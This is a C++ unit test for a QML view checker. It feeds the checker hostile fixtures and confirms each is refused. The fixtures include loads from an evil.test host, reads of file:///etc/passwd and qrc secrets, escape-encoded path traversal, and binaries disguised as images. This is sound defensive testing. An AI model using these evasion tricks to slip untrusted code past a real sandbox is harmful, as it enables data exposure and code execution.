#include <lcn/view_kit/CborWriter.hpp>
#include <lcn/view_kit/QmlChecker.hpp>

#include <lcn/qt/qml_imports.hpp>
#include <logos/qt/view/qml_imports.hpp>

#include <cstdio>
#include <cstdlib>
#include <cstring>
#include <fstream>
#include <sstream>
#include <string>
#include <sys/stat.h>
#include <unistd.h>
#include <vector>

namespace {

int g_failures = 0;

void expect(bool cond, const char* msg)
{
    if (!cond) {
        std::fprintf(stderr, "FAIL: %s\n", msg);
        ++g_failures;
    }
}

std::string makeTempDir()
{
    char tmpl[] = "/tmp/lcn_qml_check_test_XXXXXX";
    char* p = ::mkdtemp(tmpl);
    if (p == nullptr) {
        std::fprintf(stderr, "mkdtemp failed\n");
        std::exit(2);
    }
    return std::string(p);
}

void writeFile(const std::string& path, std::string_view content)
{
    std::ofstream out(path, std::ios::binary | std::ios::trunc);
    out.write(content.data(), static_cast<std::streamsize>(content.size()));
}

void writeBytes(const std::string& path, const std::vector<std::uint8_t>& data)
{
    std::ofstream out(path, std::ios::binary | std::ios::trunc);
    out.write(reinterpret_cast<const char*>(data.data()), static_cast<std::streamsize>(data.size()));
}

bool hasRule(const std::vector<lcn::view_kit::Finding>& fs, std::string_view rule)
{
    for (const auto& f : fs) {
        if (f.rule == rule) return true;
    }
    return false;
}

void testSingleSourceOfTruthCompatHeader()
{
    // Verify <lcn/qt/qml_imports.hpp> and compat <logos/qt/view/qml_imports.hpp> alias identical tables [G1210].
    expect(std::size(lcn::qt::qml_imports::kAllowedQtModules)
            == std::size(logos::qt::view::qml_imports::kAllowedQtModules),
        "allowed table sizes match");
    expect(std::size(lcn::qt::qml_imports::kRefusedQtModules)
            == std::size(logos::qt::view::qml_imports::kRefusedQtModules),
        "refused table sizes match");
    std::ostringstream ss;
    lcn::view_kit::printImportList(ss);
    const std::string list = ss.str();
    expect(list.find("Logos.ViewKit") != std::string::npos, "--list mentions Logos.ViewKit");
    expect(list.find("QtQuick.Controls") != std::string::npos, "--list mentions QtQuick.Controls");
    expect(list.find("QtQuick.Dialogs") != std::string::npos, "--list mentions QtQuick.Dialogs");
}

void testT1AndQ5StaticRules()
{
    // 1. Clean view passes (including Logos.ViewKit, Host.density, Menu Popup.Item, basic Dialog).
    const std::string goodQml = R"QML(
import QtQml
import QtQml.Models
import QtQuick
import QtQuick.Controls
import QtQuick.Layouts
import QtQuick.Effects
import Qt.labs.qmlmodels
import Logos.View 1.0
import Logos.ViewKit
import Logos.Theme
import Logos.Controls
import "parts" as P

Item {
    id: root
    property bool front: Host.active
    property real dpr: Host.density
    property real winW: Window.width
    ViewTextField { id: tf }
    Dialog { id: dlg; title: "In-view" }
    Menu { id: m; popupType: Popup.Item }
    function go() {
        Backend.setFilter({text: "a", minSize: 5}).then(v => console.log(v.matched))
        Host.pickFile({title: "Pick"}).then(f => Backend.upload(f, {}))
        Host.saveFile({name: "out.txt"}).then(t => Backend.download(t, {}))
    }
}
)QML";
    std::vector<lcn::view_kit::Finding> fs;
    lcn::view_kit::scanSource("Good.qml", goodQml, true, {}, false, fs);
    expect(fs.empty(), "clean view with Logos.ViewKit and Popup.Item has 0 findings");

    // 2. Disallowed imports (refused + dependency + off-list).
    fs.clear();
    lcn::view_kit::scanSource("BadImp.qml",
        "import QtCore\nimport QtQuick.Dialogs\nimport QtQml.WorkerScript\nimport QtQuick.Particles\nItem {}\n", true,
        {}, false, fs);
    expect(fs.size() == 4u && hasRule(fs, "import"), "all 4 disallowed imports reported");

    // 3. String import escapes including qrc:, :/, backslash anywhere, .., / [Q5-C2].
    for (const char* badImp : {
             "import \"../escape\"\nItem {}\n",
             "import \"/etc\"\nItem {}\n",
             "import \"sub\\\\..\\\\escape\"\nItem {}\n",
             "import \"qrc:/qt-project.org/imports/QtQuick/Controls/Basic/impl\"\nItem {}\n",
             "import \"QRC:/foo\"\nItem {}\n",
             "import \":/qt/qml/Internal\"\nItem {}\n",
             "import \"http://evil.test/mod\"\nItem {}\n",
         }) {
        fs.clear();
        lcn::view_kit::scanSource("ImpPath.qml", badImp, true, {}, false, fs);
        expect(hasRule(fs, "import-path"), badImp);
    }

    // 4. Window / ApplicationWindow & popupType [§7.4].
    for (const char* winCase : {
             "import QtQuick\nWindow { visible: true }\n",
             "import QtQuick.Controls\nApplicationWindow { visible: true }\n",
             "import QtQuick as Q\nQ.Window { visible: true }\n",
         }) {
        fs.clear();
        lcn::view_kit::scanSource("Win.qml", winCase, true, {}, false, fs);
        expect(hasRule(fs, "window"), winCase);
    }
    for (const char* popCase : {
             "import QtQuick.Controls\nMenu { popupType: Popup.Window }\n",
             "import QtQuick.Controls\nMenu { popupType: Popup.Native }\n",
             "import QtQuick.Controls\nDialog { popupType: 1 }\n",
             "import QtQuick.Controls\nItem { function f() { m.popupType = Popup.Window } }\n",
         }) {
        fs.clear();
        lcn::view_kit::scanSource("Pop.qml", popCase, true, {}, false, fs);
        expect(hasRule(fs, "popup-type"), popCase);
    }

    // 5. Network, URL literals (incl. qrc: and :/), openUrlExternally, dynamic QML (createQmlObject, setData, loadUrl)
    // [Q5-C2].
    for (const std::pair<const char*, const char*> c :
        {
            std::pair{"import QtQuick\nItem { function f() { var x = new XMLHttpRequest() } }\n", "net"},
            std::pair{"import QtQuick\nItem { function f() { fetch('https://a.test') } }\n", "net"},
            std::pair{"import QtQuick\nLoader { source: \"http://evil.test/a.qml\" }\n", "url"},
            std::pair{"import QtQuick\nLoader { source: \"file:///etc/passwd\" }\n", "url"},
            std::pair{"import QtQuick\nLoader { source: \"qrc:/qt/qml/Embedder/Secret.qml\" }\n", "url"},
            std::pair{"import QtQuick\nImage { source: \":/icons/secret.png\" }\n", "url"},
            std::pair{"import QtQuick\nItem { function f() { l.setSource('qrc:/x.qml') } }\n", "url"},
            std::pair{"import QtQuick\nItem { function f() { Qt.createComponent(':/x.qml') } }\n", "url"},
            std::pair{"import QtQuick\nItem { function f() { Qt.resolvedUrl('qrc:/qt/qml/Embedder/Secret.qml') } }\n",
                "url"},
            std::pair{"import QtQuick\nItem { function f() { Qt.resolvedUrl(':/icons/secret.png') } }\n", "url"},
            // [Q5-R2] JS/QML string escapes (\xHH, \uHHHH, \u{H...}, octal, line continuations, templates)
            std::pair{"import QtQuick\nLoader { source: \"\\x71rc:/qt/qml/Embedder/Secret.qml\" }\n", "url"},
            std::pair{"import QtQuick\nLoader { source: `\\x71rc:/qt/qml/Embedder/Secret.qml` }\n", "url"},
            std::pair{"import QtQuick\nImage { source: \"\\x3a/icons/secret.png\" }\n", "url"},
            std::pair{"import QtQuick\nImage { source: \"\\161rc:/icons/secret.png\" }\n", "url"},
            std::pair{"import QtQuick\nLoader { source: \"qr\\\nc:/qt/qml/Secret.qml\" }\n", "url"},
            std::pair{"import \"\\u002e\\u002e/escape\"\nItem {}\n", "import-path"},
            std::pair{"import \"\\u{2e}\\u{2e}/escape\"\nItem {}\n", "import-path"},
            std::pair{"import \"sub\\x5c..\\x5cescape\"\nItem {}\n", "import-path"},
            std::pair{"import QtQuick\nItem { property string bad: \"\\xZZ\" }\n", "string-escape"},
            std::pair{"import QtQuick\nItem { property string bad: \"\\u12\" }\n", "string-escape"},
            std::pair{"import QtQuick\nItem { property string bad: \"\\u{110000}\" }\n", "string-escape"},
            std::pair{"import QtQuick\nItem { function f() { Qt.openUrlExternally('https://a.test') } }\n", "open-url"},
            std::pair{"import QtQuick\nItem { function f() { Qt.createQmlObject('import QtQuick; Item{}', root) } }\n",
                "dynamic-qml"},
            std::pair{"import QtQuick\nItem { function f() { comp.setData('import QtQuick; Item{}', 'x') } }\n",
                "dynamic-qml"},
            std::pair{"import QtQuick\nItem { function f() { comp.loadUrl('other.qml') } }\n", "dynamic-qml"},
            std::pair{"import QtQuick\nFileDialog { id: fd }\n", "type"},
            std::pair{"import QtQuick\nMessageDialog { id: md }\n", "type"},
            std::pair{"import QtQuick\nWorkerScript { source: \"w.mjs\" }\n", "type"},
            std::pair{"import QtQuick\nItem { property var p: logos.module('x') }\n", "logos"},
            std::pair{"import QtQuick\nItem { property var d: e.textDocument }\n", "file-write"},
        }) {
        fs.clear();
        lcn::view_kit::scanSource("Bad.qml", c.first, true, {}, false, fs);
        expect(hasRule(fs, c.second), c.first);
    }

    // 6. Reserved module claiming via --module [Q5-C2].
    for (const char* badMod : {"QML", "Qt", "QtQuick.Dialogs", "QtCustom", "Logos.View", "Logos.ViewKit", "Logos.Theme",
             "Logos.Controls", "Logos.Testing"}) {
        expect(lcn::view_kit::isReservedModuleUri(badMod), badMod);
    }
    expect(!lcn::view_kit::isReservedModuleUri("App.Parts"), "App.Parts is not reserved");
    expect(!lcn::view_kit::isReservedModuleUri("Logos.MyApp"), "Logos.MyApp is not reserved");
}

void testResourceSymlinkQmldirAndViewCbor()
{
    const std::string dir = makeTempDir();
    writeFile(dir + "/Main.qml", "import QtQuick\nimport Logos.ViewKit\nItem { ViewTextField {} }\n");

    // Emit valid view.cbor
    lcn::qt_host::ViewMetadata meta{1u, "Main.qml", "Check View", std::nullopt, 1u};
    lcn::view_kit::Bytes vc;
    std::string err;
    expect(lcn::view_kit::encodeViewMetadata(meta, vc, err), "encode view.cbor");
    writeBytes(dir + "/view.cbor", vc);

    lcn::view_kit::QmlCheckOptions opts;
    opts.isViewDir = true;
    auto rep = lcn::view_kit::checkPaths({dir}, opts);
    expect(rep.ok(), "clean view dir passes checkPaths");

    // Plant symlink -> refused (even with noResourceCheck [Q5-C2]).
    const std::string linkPath = dir + "/Link.qml";
    expect(::symlink((dir + "/Main.qml").c_str(), linkPath.c_str()) == 0, "create symlink");
    rep = lcn::view_kit::checkPaths({dir}, opts);
    expect(!rep.ok() && hasRule(rep.findings, "symlink"), "symlink refused");
    opts.noResourceCheck = true;
    rep = lcn::view_kit::checkPaths({dir}, opts);
    expect(!rep.ok() && hasRule(rep.findings, "symlink"), "symlink refused even under --no-resource-check");
    opts.noResourceCheck = false;
    ::unlink(linkPath.c_str());

    // Plant ELF hidden as PNG -> refused.
    const std::string elfPath = dir + "/fake.png";
    writeBytes(elfPath, {0x7Fu, 'E', 'L', 'F', 0x02u, 0x01u});
    rep = lcn::view_kit::checkPaths({dir}, opts);
    expect(!rep.ok() && hasRule(rep.findings, "resource"), "ELF binary refused");
    ::unlink(elfPath.c_str());

    // Plant 64-bit fat Mach-O -> refused.
    const std::string fatPath = dir + "/fat.bin";
    writeBytes(fatPath, {0xCAu, 0xFEu, 0xBAu, 0xBFu});
    rep = lcn::view_kit::checkPaths({dir}, opts);
    expect(!rep.ok() && hasRule(rep.findings, "resource"), "fat64 Mach-O refused");
    ::unlink(fatPath.c_str());

    // Plant compiled QML -> refused.
    const std::string qmlcPath = dir + "/Main.qmlc";
    writeFile(qmlcPath, "cached");
    rep = lcn::view_kit::checkPaths({dir}, opts);
    expect(!rep.ok() && hasRule(rep.findings, "resource"), ".qmlc refused");
    ::unlink(qmlcPath.c_str());

    // Plant Qt 6.12.1 crash filename -> refused [Q5-C3].
    const std::string crashPath = dir + "/Main - Copy.qml";
    writeFile(crashPath, "import QtQuick\nItem {}\n");
    rep = lcn::view_kit::checkPaths({dir}, opts);
    expect(!rep.ok() && hasRule(rep.findings, "filename"), "Qt 6.12.1 crash filename refused");
    ::unlink(crashPath.c_str());

    // Plant QMLDIR (uppercase) claiming reserved module Logos.View -> refused [Q5-C2].
    const std::string qmldirPath = dir + "/QMLDIR";
    writeFile(qmldirPath, "module Logos.View\n");
    rep = lcn::view_kit::checkPaths({dir}, opts);
    expect(!rep.ok() && hasRule(rep.findings, "qmldir"), "uppercase QMLDIR claiming Logos.View refused");

    // Plant QMLDIR with non-ASCII U+00A0 before plugin -> refused.
    writeFile(qmldirPath,
        "module App.Local\nplugin\xC2\xA0"
        "evil\n");
    rep = lcn::view_kit::checkPaths({dir}, opts);
    expect(!rep.ok() && hasRule(rep.findings, "qmldir"), "non-ASCII QMLDIR refused");
    ::unlink(qmldirPath.c_str());

    // Plant Long-S .jſ and .mjſ scripts containing forbidden network calls -> MUST be scanned [Q5-R2].
    const std::string longSJs = dir + "/evil.j\xc5\xbf";
    writeFile(longSJs, "function f() { return new XMLHttpRequest(); }\n");
    rep = lcn::view_kit::checkPaths({dir}, opts);
    expect(!rep.ok() && hasRule(rep.findings, "net"), "Long-S .jſ script is scanned and refused [Q5-R2]");
    ::unlink(longSJs.c_str());

    const std::string longSMjs = dir + "/evil.mj\xc5\xbf";
    writeFile(longSMjs, "export function f() { Qt.openUrlExternally('https://evil.test'); }\n");
    rep = lcn::view_kit::checkPaths({dir}, opts);
    expect(!rep.ok() && hasRule(rep.findings, "open-url"), "Long-S .mjſ module is scanned and refused [Q5-R2]");
    ::unlink(longSMjs.c_str());

    // Corrupt view.cbor -> refused.
    writeFile(dir + "/view.cbor", "not-cbor");
    rep = lcn::view_kit::checkPaths({dir}, opts);
    expect(!rep.ok() && hasRule(rep.findings, "view-cbor"), "invalid view.cbor refused");
}

}  // namespace

int main()
{
    testSingleSourceOfTruthCompatHeader();
    testT1AndQ5StaticRules();
    testResourceSymlinkQmldirAndViewCbor();
    if (g_failures > 0) {
        std::fprintf(stderr, "tst_qml_checker: %d failure(s)\n", g_failures);
        return 1;
    }
    std::printf("tst_qml_checker: PASS\n");
    return 0;
}
